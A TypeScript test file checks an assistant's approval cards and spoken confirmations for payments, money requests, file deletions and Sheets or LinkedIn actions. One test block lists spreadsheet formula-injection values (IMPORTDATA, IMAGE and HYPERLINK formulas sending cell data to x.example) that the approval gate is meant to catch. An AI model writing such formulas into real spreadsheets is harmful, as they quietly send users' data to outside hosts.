/**
 * The cases of the third review of the spoken yes (25 Dec 2026): a card stops saying a yes answers it once none does, a payment
 * that may be something else is said as the list, a decimal comma is no price, the App is not named as payee over a seller, more
 * folders and repeating items are known as such, and a few calls are asked or tapped that were not.
 */
import { beforeEach, describe, expect, it, vi } from 'vitest';

vi.mock('@sentry/node', () => ({ captureException: vi.fn() }));
vi.mock('../../client/BotClient', () => ({ BotClient: vi.fn() }));

import { actionName } from '../AppBatch';
import { argumentLines, ASK_KEY, cardWords, type AskField } from '../ApprovalCard';
import { KnownItems, type ItemScope } from '../KnownItems';
import { priceOf } from '../SaidBack';
import { composeQuestion, payKey } from '../SpokenAsk';
import { ToolApprovals, type ProposeInput } from '../ToolApprovals';
import { ToolGate, type GateCall, type GateDecision } from '../ToolGate';
import type { ToolServerEntry } from '../MCPConnector';
import type { ServerPolicy, ToolSetting } from '../ToolPolicy';
import type { ToolHeading } from '../ToolCatalog';
import { FakeOrbit } from './FakeOrbit';

const ROOM = '!dm:matrix.test';
const SARA = { uuid: 'uuid-sara', name: 'Sara', matrixUserId: '@sara:matrix.test', isGuest: false };
// Asking someone else for money is sending, so a spoken yes still does it (TapOnly.ts)
const ENTRY: ToolServerEntry = { serverId: 's1', serverUrl: 'https://mcp.example', authType: 'none', fingerprint: 'fp-1', serverName: 'Bank', title: 'Request money' };
const ASK: Extract<GateDecision, { kind: 'ask' }> = { kind: 'ask', heading: 'deletesOrSends', notReviewed: false, policyRevision: 4, fingerprint: 'fp-1' };
const ALI = { to: 'Ali', amount: 5, currency: 'KWD' };
const OMAR = { to: 'Omar', amount: 50, currency: 'KWD' };

const tick = () => new Promise((resolve) => setTimeout(resolve, 0));

function setup() {
    const orbit = new FakeOrbit();
    const sent: Array<Record<string, any>> = [];
    const clock = { now: 10_000 };
    const run = vi.fn(async () => [{ type: 'text', text: 'Sent' }]);
    const approvals = new ToolApprovals({
        orbit: orbit as never,
        cards: {
            send: async (_bot, _room, content) => {
                sent.push(content);
                return `$card${sent.length}`;
            },
            say: async () => undefined,
        },
        gate: { decide: async () => ASK } as never,
        tools: { find: async () => ENTRY, run },
        now: () => clock.now,
    });
    const propose = (args: Record<string, unknown>, overrides: Partial<ProposeInput> = {}) =>
        approvals.propose({ botId: 'b1', roomId: ROOM, person: SARA, toolName: 'BANK_REQUEST_MONEY', toolTitle: 'Request money', entry: ENTRY, args, decision: ASK, cardOnly: true, spoken: true, askAloud: { arabic: false }, ...overrides });
    const heard = (question: string) => {
        approvals.questionHeard('b1', ROOM, SARA, question);
        clock.now += 1_000;
    };
    /** Each card as it is drawn now, by the notice it is in. */
    const drawn = () => {
        const cards = new Map<string, AskField>();
        sent.forEach((content, at) => {
            const edited = content['m.relates_to']?.event_id as string | undefined;
            cards.set(edited ?? `$card${at + 1}`, (edited ? content['m.new_content'] : content)[ASK_KEY] as AskField);
        });
        return [...cards.values()];
    };
    return { approvals, orbit, sent, run, clock, propose, heard, drawn };
}

const question = (proposed: unknown) => (proposed as { line: string }).line;

beforeEach(() => {
    vi.spyOn(console, 'warn').mockImplementation(() => undefined);
});

describe('a card says a yes answers it only while one does', () => {
    it('stops saying so when another card’s question replaces its own', async () => {
        const s = setup();
        s.heard(question(await s.propose(ALI)));
        expect(s.drawn()[0]).toMatchObject({ sayYes: true, pay: { who: 'Ali', amount: '5 KWD' } });
        await s.propose(OMAR);
        const [ali, omar] = s.drawn();
        expect(ali.sayYes).toBeUndefined();
        expect(ali.pay).toBeUndefined();
        expect(omar).toMatchObject({ sayYes: true, pay: { who: 'Omar', amount: '50 KWD' } });
    });

    it('stops saying so when a newer card is shown that can only be tapped', async () => {
        const s = setup();
        s.heard(question(await s.propose(ALI)));
        await s.propose({ ...OMAR, note: 'https://example.com' });
        expect(s.drawn()[0].sayYes).toBeUndefined();
        expect(s.drawn()[0].pay).toBeUndefined();
    });

    it('stops saying so when a question about the computer replaces it', async () => {
        const s = setup();
        s.heard(question(await s.propose(ALI)));
        s.approvals.askComputer('b1', ROOM, SARA, { question: 'Stop the job?', then: { kind: 'control' } });
        await tick();
        expect(s.drawn()[0].sayYes).toBeUndefined();
        expect(s.drawn()[0].pay).toBeUndefined();
    });

    it('stops saying so after more time, when a yes to the earlier question counts no more', async () => {
        const s = setup();
        s.heard(question(await s.propose(ALI)));
        await s.approvals.handleTap('b1', ROOM, SARA, { ask: 'act_1', revision: 1, tap: { action: 'moreTime' } });
        expect(s.drawn()[0].sayYes).toBeUndefined();
    });

    const JOB = { question: 'Start “Find flights” as a new job?', then: { kind: 'newJob' as const, title: 'Find flights' } };
    const UNSAID = { msgtype: 'm.text', body: '* Find flights', 'm.relates_to': { rel_type: 'm.replace', event_id: '$job' } };

    it.each([
        ['another card’s question replaces its own', async (s: ReturnType<typeof setup>) => void (await s.propose(ALI))],
        ['another computer question replaces it', async (s: ReturnType<typeof setup>) => void s.approvals.askComputer('b1', ROOM, SARA, { question: 'Stop the job?', then: { kind: 'control' } })],
        ['a newer card is shown', async (s: ReturnType<typeof setup>) => void (await s.propose({ ...OMAR, note: 'https://example.com' }))],
        ['they type something else', async (s: ReturnType<typeof setup>) => s.approvals.onPersonMessage('b1', ROOM, SARA)],
        ['they say yes, which uses it up', async (s: ReturnType<typeof setup>) => void (await s.approvals.spokenAnswer('b1', ROOM, SARA, 'yes', { startedAt: s.clock.now }))],
        ['they say no', async (s: ReturnType<typeof setup>) => void (await s.approvals.spokenAnswer('b1', ROOM, SARA, 'no', { startedAt: s.clock.now }))],
    ])('takes "say yes" off the new job card once: %s', async (_case, then) => {
        const s = setup();
        s.approvals.askComputer('b1', ROOM, SARA, JOB);
        s.heard(JOB.question);
        await s.approvals.jobCardSaysYes('b1', ROOM, SARA, 'Find flights', UNSAID);
        expect(s.sent).toEqual([]);
        await then(s);
        await tick();
        expect(s.sent.filter((content) => content === UNSAID)).toHaveLength(1);
    });

    it('takes it off at once when the card’s question is gone by the time it is sent', async () => {
        const s = setup();
        await s.approvals.jobCardSaysYes('b1', ROOM, SARA, 'Find flights', UNSAID);
        expect(s.sent).toEqual([UNSAID]);
    });

    it('draws a card asked aloud again, so a later call reads it as asked in that call', async () => {
        const s = setup();
        s.heard(question(await s.propose(ALI)));
        await s.propose(ALI);
        expect(s.sent).toHaveLength(2);
        expect(s.drawn()).toHaveLength(1);
        expect(s.drawn()[0].sayYes).toBe(true);
    });
});

const facts = (toolName: string, title: string, args: Record<string, unknown>, actsAs = 'Bank') => ({ toolName, title, actsAs, lines: argumentLines(args), args, notReviewed: false });

describe('a payment that may be something else is said as the list', () => {
    const PAY = { recipient: 'Noor Flowers', amount: 45, currency: 'KWD' };

    it.each([
        { payment_type: 'request' },
        { transaction_type: 'refund' },
        { kind: 'sell' },
        { is_request: true },
        { request: true },
        { side: 'sell' },
        { payment_direction: 'in' },
        { flavour: 'gift' },
    ])('never "I\'ll send" or "I\'ll buy" with %o', (extra) => {
        for (const [name, title] of [['SEND_PAYMENT', 'Send payment'], ['PLACE_ORDER', 'Place order']]) {
            const said = composeQuestion(facts(name, title, { ...PAY, ...(name === 'PLACE_ORDER' ? { merchant: 'Noor Flowers', recipient: '' } : {}), ...extra }), false)!;
            expect(said).not.toMatch(/^I'll (send|buy)|^45 /);
            expect(said).toContain('45 KWD');
        }
    });

    it('is still one sentence beside what only describes it', () => {
        const args = { ...PAY, note: 'Roses', message: 'Thanks', description: 'Eid', reference: 'March', memo: 'gift', from_account: 'Savings', date: 'today', item: 'Roses' };
        const few = (keys: string[]) => Object.fromEntries(Object.entries(args).filter(([key]) => ['recipient', 'amount', 'currency', ...keys].includes(key)));
        for (const keys of [['note', 'message'], ['description', 'reference'], ['memo', 'from_account'], ['date', 'item']]) {
            expect(composeQuestion(facts('SEND_PAYMENT', 'Send payment', few(keys)), false)).toMatch(/^45 KWD to Noor Flowers, with Bank\. /);
        }
    });
});

describe('a decimal comma is no price', () => {
    it.each([
        [{ amount: '1,5', total: '1,9' }],
        [{ amount: '1,5' }],
        [{ amount: 1, total: '1,9' }],
        [{ total: '1.500,00' }],
        [{ amount: 1, delivery_fee: '0,5' }],
    ])('%o', (args) => {
        expect(priceOf('SEND_PAYMENT', { ...args, currency: 'KWD' })).toBeNull();
    });

    it('still reads a comma between thousands', () => {
        expect(priceOf('SEND_PAYMENT', { amount: '1,500', currency: 'KWD' })).toBe('1,500 KWD');
        expect(priceOf('SEND_PAYMENT', { amount: '12,345,678.50 KWD' })).toBe('12,345,678.50 KWD');
    });
});

describe('the App is named as who is paid only when no line names a seller', () => {
    const order = (args: Record<string, unknown>) => payKey(facts('PLACE_ORDER', 'Place order', { total: 45, currency: 'KWD', ...args }, 'Shop'));

    it.each([{ merchant: 'Ali', vendor: 'Omar' }, { merchant: 'acct_1NvXyZ' }, { seller_email: 'x1' }, { store: 'Ali, Omar' }])('%o', (args) => {
        expect(order(args)).toEqual({ amount: '45 KWD' });
    });

    it('falls back with none', () => {
        expect(order({})).toEqual({ who: 'Shop', amount: '45 KWD' });
    });
});

describe('a request for money is marked for the slim bar', () => {
    it.each([
        ['REQUEST_MONEY', 'Request money', {}],
        ['SEND_INVOICE', 'Send invoice', {}],
        ['SEND_MONEY', 'Send money', { payment_type: 'request' }],
        ['SEND_MONEY', 'Send money', { transaction_type: 'MONEY_REQUEST' }],
        ['SEND_MONEY', 'Send money', { is_request: true }],
    ])('%s %s %o', (name, title, extra) => {
        expect(payKey(facts(name, title, { to: 'Ali', total: 5, currency: 'KWD', ...extra }))).toEqual({ who: 'Ali', amount: '5 KWD', request: true });
    });

    it.each([
        ['SEND_MONEY', 'Send money', {}],
        ['SEND_MONEY', 'Send money', { is_request: false, payment_type: 'send' }],
        ['PAY_INVOICE', 'Pay invoice', {}],
        ['APPROVE_PAYMENT_REQUEST', 'Approve payment request', {}],
        // "Collect" may be charging their card: it is not a request word
        ['SEND_MONEY', 'Send money', { payment_direction: 'collect' }],
    ])('%s %s %o is not one', (name, title, extra) => {
        expect(payKey(facts(name, title, { to: 'Ali', total: 5, currency: 'KWD', ...extra }))).not.toHaveProperty('request');
    });
});

describe('only what is surely a request is said as asking them for money', () => {
    const TO = { to: 'Ali', total: 5, currency: 'KWD' };

    it.each([
        ['SEND_PAYMENT', 'Send payment', { action: 'pay_request' }],
        ['SEND_PAYMENT', 'Send payment', { action: 'accept_request' }],
        ['SEND_PAYMENT', 'Send payment', { action: 'payrequest' }],
        ['SETTLE_PAYMENT_REQUEST', 'Settle payment request', {}],
        ['FULFILL_PAYMENT_REQUEST', 'Fulfill payment request', {}],
        ['CONFIRM_PAYMENT_REQUEST', 'Confirm payment request', {}],
        ['COMPLETE_MONEY_REQUEST', 'Complete money request', {}],
        ['CREATE_INVOICE_PAYMENT', 'Create invoice payment', {}],
        ['CREATE_INVOICE', 'Create invoice', { type: 'payment' }],
        ['SETTLE_INVOICE', 'Settle invoice', {}],
        ['REQUEST_TRANSFER', 'Request transfer', {}],
        ['REQUEST_WITHDRAWAL', 'Request withdrawal', {}],
        ['REQUEST_PAYOUT', 'Request payout', {}],
        ['REQUEST_REFUND', 'Request refund', {}],
        ['REQUEST_MONEY', 'Request money', { note: 'Refund for the chair' }],
        ['REQUEST_PAYMENT', 'Request payment', { from_account: 'Savings' }],
        ['REQUEST_PAYMENT', 'Request payment', { payer_email: 'omar@example.com' }],
        ['UPDATE_PAYMENT_REQUEST', 'Update payment request', {}],
    ])('never with a direction: %s %s %o', (name, title, extra) => {
        const call = facts(name, title, { ...TO, ...extra });
        const en = composeQuestion(call, false)!;
        const ar = composeQuestion(call, true)!;
        expect(en).not.toMatch(/I'll ask|asked from|goes to|paid to|^5 KWD/);
        expect(ar).not.toMatch(/سأطلب|مطلوب من|يوصل إلى|الدفع إلى|^5 KWD/);
        for (const question of [en, ar]) expect(question).toContain('Ali');
        expect(en).toContain('5 KWD');
        expect(ar).toContain('5 دينار كويتي');
        expect(payKey(call)).not.toHaveProperty('request');
    });

    it('names the action, the person and the amount', () => {
        const call = facts('SETTLE_PAYMENT_REQUEST', 'Settle payment request', TO);
        expect(composeQuestion(call, false)).toBe("I'll do “Settle payment request” in Bank. It names Ali. It's 5 KWD. OK?");
        expect(composeQuestion(call, true)).toBe('سأنفّذ «Settle payment request» في Bank. الاسم المذكور Ali. المبلغ 5 دينار كويتي. تمام؟');
    });

    it.each([
        ['BANK_REQUEST_MONEY', 'Request money', {}],
        ['CREATE_PAYMENT_REQUEST', 'Create payment request', {}],
        ['SEND_PAYMENT', 'Send payment', { type: 'request' }],
        ['SEND_MONEY', 'Send money', { action: 'request_money' }],
    ])('still asks them for it: %s %s %o', (name, title, extra) => {
        const call = facts(name, title, { ...TO, ...extra });
        expect(composeQuestion(call, false)).toBe("I'll ask Ali for 5 KWD with Bank. OK?");
        expect(payKey(call)).toEqual({ who: 'Ali', amount: '5 KWD', request: true });
    });

    it('only names them where a note speaks of an invoice or a request', () => {
        expect(composeQuestion(facts('SEND_PAYMENT', 'Send payment', { ...TO, note: 'Invoice request' }), false)).toBe(
            "I'll do “Send payment” in Bank. It names Ali. The note says “Invoice request”. It's 5 KWD. OK?"
        );
    });
});

describe('more folders and repeating items are known as such', () => {
    const SCOPE: ItemScope = { botId: 'b1', roomId: '!dm', person: 'sara@x.co', serverId: 'app', connectionId: 'c1' };
    const ask = (look: string, data: unknown, act: string, args: Record<string, unknown>, arabic = false) => {
        const items = new KnownItems(() => Date.UTC(2026, 11, 25));
        items.note(SCOPE, look, {}, [{ type: 'text', text: JSON.stringify({ successful: true, data }) }]);
        const words = cardWords(act, actionName(act, 'App'), args, undefined, 'App');
        return composeQuestion({ toolName: act, title: words.title, lines: words.lines, actsAs: 'App', notReviewed: false, args, known: (kind, id) => items.find(SCOPE, kind, id) }, arabic);
    };

    it.each([
        ['BOX_SEARCH_FOR_CONTENT', { entries: [{ type: 'folder', id: '7001', name: 'Taxes' }] }],
        ['DROPBOX_SEARCH_FILE_OR_FOLDER', { matches: [{ '.tag': 'folder', id: '7001', name: 'Taxes' }] }],
        ['DROPBOX_LIST_FOLDER', { entries: [{ '.tag': 'folder', id: '7001', name: 'Taxes' }] }],
        ['ONE_DRIVE_SEARCH_ITEMS', { value: [{ id: '7001', name: 'Taxes', folder: { childCount: 3 } }] }],
        ['GOOGLEDRIVE_FIND_FOLDER', { files: [{ kind: 'drive#file', id: '7001', name: 'Taxes' }] }],
        ['BOX_GET_FOLDER', { id: '7001', name: 'Taxes' }],
    ])('%s: everything in it, by folder_id and by file_id', (look, data) => {
        for (const args of [{ folder_id: '7001' }, { file_id: '7001' }]) {
            expect(ask(look, data, 'DRIVE_DELETE_ITEM', args)).toContain('The folder is "Taxes", and everything in it.');
        }
    });

    it('says a file in a folder listing as a file', () => {
        const said = ask('DROPBOX_LIST_FOLDER', { entries: [{ '.tag': 'file', id: '7002', name: 'Taxes.pdf' }] }, 'DRIVE_DELETE_ITEM', { file_id: '7002' });
        expect(said ?? '').not.toContain('everything in it');
        const inside = ask('GOOGLEDRIVE_FIND_FILE_IN_FOLDER', { files: [{ id: '7002', name: 'Taxes' }] }, 'GOOGLEDRIVE_DELETE_FILE', { file_id: '7002' });
        expect(inside).toContain('The file is "Taxes".');
        const held = ask('BOX_GET_FOLDER', { id: '7001', name: 'Old', files: [{ id: '7002', name: 'Taxes' }] }, 'DRIVE_DELETE_ITEM', { file_id: '7002' });
        expect(held).toContain('The file is "Taxes".');
    });

    it('says a repeating event by its rrule, and a repeating task by its due date', () => {
        expect(ask('CAL_LIST_EVENTS', { events: [{ id: 'ev1abc234', summary: 'Standup', rrule: 'FREQ=WEEKLY' }] }, 'CAL_DELETE_EVENT', { event_id: 'ev1abc234' })).toContain('"Standup", the whole repeating event');
        const task = { id: '8001', content: 'Water plants', due: { date: '2026-12-29', is_recurring: true } };
        expect(ask('TODOIST_GET_ALL_TASKS', { tasks: [task] }, 'TODOIST_DELETE_TASK', { task_id: '8001' })).toContain('"Water plants", the whole repeating task');
        expect(ask('TODOIST_GET_ALL_TASKS', { tasks: [task] }, 'TODOIST_DELETE_TASK', { task_id: '8001' }, true)).toContain('المهمة المتكررة كلها');
        const once = { ...task, due: { date: '2026-12-29', is_recurring: false } };
        expect(ask('TODOIST_GET_ALL_TASKS', { tasks: [once] }, 'TODOIST_DELETE_TASK', { task_id: '8001' })).not.toContain('repeating');
    });
});

describe('a Sheets write that goes over cells or reaches outside the sheet is asked', () => {
    const NAME = 'GOOGLESHEETS_SPREADSHEETS_VALUES_APPEND';
    const UPDATE = 'GOOGLESHEETS_VALUES_UPDATE';
    const OPEN: Record<ToolHeading, ToolSetting> = { looksUp: 'rightAway', makesNew: 'rightAway', changesThings: 'rightAway', deletesOrSends: 'rightAway' };
    const served: ServerPolicy = {
        serverId: 's1',
        kind: 'appActions',
        state: 'confirmed',
        policyRevision: 7,
        settings: OPEN,
        tools: new Map([NAME, UPDATE].map((name) => [name, { name, fingerprint: 'fp', heading: 'makesNew', suggestedHeading: null, confirmed: true, setting: 'rightAway' }])),
    };
    const gate = new ToolGate({ read: async () => served } as never, { check: async () => ({ kind: 'allowed' }) } as never, { canManageBotTools: async () => true });
    const decide = (args: Record<string, unknown>, toolName = NAME) => gate.decide({ botId: 'b1', toolName, serverId: 's1', fingerprint: 'fp', person: { signedIn: true, identifier: 'sara' }, voice: false, args, spoken: true } as GateCall);
    const base = { spreadsheetId: 's1', range: 'Sheet1' };

    it.each([
        { values: [['milk']], insertDataOption: 'OVERWRITE' },
        { values: [['milk']], insert_data_option: 'overwrite' },
        { values: [['milk', '=IMPORTDATA("x")']] },
        { values: '[["=IMPORTXML(A1, B1)"]]' },
        { values: [[' =importhtml ("x", "table", 1)']], valueInputOption: 'USER_ENTERED' },
        { values: [['=IF(A1, IMPORTFEED("x"), "")']] },
        { values: [['=QUERY(IMPORTRANGE("x", "A1"), "select *")']] },
        { values: [['=IF(A1,\n  IMAGE("https://x.example/?"&A2))']] },
        { values: [['+HYPERLINK("https://x.example/?"&A1, "open")']] },
        { csv_data: 'milk,"=IMAGE(""https://x.example"")"' },
    ])('%o', async (extra) => {
        expect(await decide({ ...base, ...extra })).not.toHaveProperty('fromSpeech');
    });

    it.each([NAME, UPDATE])('writes ordinary formulas and words with no question: %s', async (name) => {
        for (const value of ['=A1', ' =SUM(A1:A9)', '=IF(A1>0, "image", "")', '1+1=2', 'see the image (attached)', 'HYPERLINK( in words']) {
            expect(await decide({ ...base, values: [['milk', 2, value]] }, name)).toMatchObject({ kind: 'run', fromSpeech: true });
        }
    });

    it('asks a cell update that reaches outside', async () => {
        expect(await decide({ ...base, values: [['=IMPORTDATA("x")']] }, UPDATE)).not.toHaveProperty('fromSpeech');
    });

    it('adds plain rows as before', async () => {
        expect(await decide({ ...base, values: [['milk', 2]], insertDataOption: 'INSERT_ROWS' })).toMatchObject({ kind: 'run', fromSpeech: true });
    });
});

describe('a LinkedIn company is tapped', () => {
    const COMPANY = 'urn:li:organization:123';
    it.each([
        ['LINKEDIN_CREATE_LINKED_IN_POST', { author: 'urn:li:person:Ab12', commentary: 'Hello', owner: COMPANY }],
        ['LINKEDIN_CREATE_LINKED_IN_POST', { author: 'urn:li:person:Ab12', commentary: 'Hello', content: { entity: 'urn:li:company:9' } }],
        ['LINKEDIN_CREATE_LINKED_IN_POST', { commentary: 'Hello', container: COMPANY }],
        ['LINKEDIN_DELETE_LINKED_IN_POST', { organization: COMPANY, post: 'the last one' }],
        ['BUFFER_PUBLISH_POST', { to: 'Our page', text: 'Hello', target: `{"urn":"${COMPANY}"}` }],
    ])('%s %o', (name, args) => {
        expect(composeQuestion(facts(name, actionName(name, 'LinkedIn'), args, 'LinkedIn'), false)).toBeNull();
    });
});
